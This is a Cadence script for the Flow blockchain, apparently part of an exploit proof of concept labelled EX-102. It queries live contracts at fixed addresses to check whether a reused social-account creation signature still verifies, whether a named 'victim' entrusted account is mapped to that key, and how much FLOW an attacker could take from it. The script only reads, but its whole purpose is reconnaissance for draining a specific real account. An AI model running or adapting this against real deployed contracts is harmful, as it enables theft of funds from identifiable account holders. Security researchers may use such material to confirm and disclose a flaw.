import FungibleToken from 0xf233dcee88fe0abe
import ETHUtils from 0xd2abb5dbf5e08666
import EVMAgent from 0xd2abb5dbf5e08666
import FRC20AccountsPool from 0xd2abb5dbf5e08666

// Read-only preflight for EX-102 PoC victim / public creation signature.
// Verifies deployed ETHUtils signature check, live agency/accounts-pool mapping, and balances.
access(all) fun main(): {String: AnyStruct} {
    let agencyAddr = 0xe06b3e160d04ca42 as Address
    let entrustedAddr = 0xb863a5c15d583baa as Address
    let platform = "Fixes"
    let platformId = "72b3407c-9bef-4246-84d6-876bcf3062fc"
    let pk = "9e6be5797eb35875b15f5020afe722bfad0ba55e2bea42bfddc9abbeeeeeccc92ef1a2bc0d4ad5e5c6e7ef0f71d9a9d3533a95b178d8d19c2c0588f827fd83d5"
    let sig = "0b2b5a2d977c55a1d66e7e63f18da66f53d631b86429ce97279c3c40f141094751cd08fa5f598884ea07209be256519618c0d0501805826beef137e1c0c7a435"
    let ts: UInt64 = 1723462999885

    let evmAddr = ETHUtils.getETHAddressFromPublicKey(hexPublicKey: pk)
    let msg = "op=create-entrusted-account-by-social(String|String),params="
        .concat(platform).concat("|").concat(platformId)
        .concat(",address=").concat(evmAddr)
        .concat(",timestamp=").concat(ts.toString())
    let valid = ETHUtils.verifySignature(hexPublicKey: pk, hexSignature: sig, message: msg)
    let agency = EVMAgent.borrowAgency(agencyAddr)
    let accountKey = agency?.getAccountKey(evmAddr) ?? ""
    let mappedAddr = FRC20AccountsPool.borrowAccountsPool().getEntrustedAccountAddress(accountKey)
    let managedSocial = agency?.isSocialIDManaged(platform, platformId) ?? false
    let entrustedBal = getAccount(entrustedAddr)
        .capabilities.borrow<&{FungibleToken.Balance}>(/public/flowTokenBalance)?.balance ?? 0.0
    return {
        "evmAddress": evmAddr,
        "signatureValid": valid,
        "accountKey": accountKey,
        "poolMappedToVictim": mappedAddr == entrustedAddr,
        "agencyManagedSocial": managedSocial,
        "entrustedAddr": entrustedAddr.toString(),
        "entrustedBalanceFLOW": entrustedBal,
        "expectedAttackerReceivableFLOW": entrustedBal > 0.01 ? entrustedBal - 0.01 : 0.0
    }
}
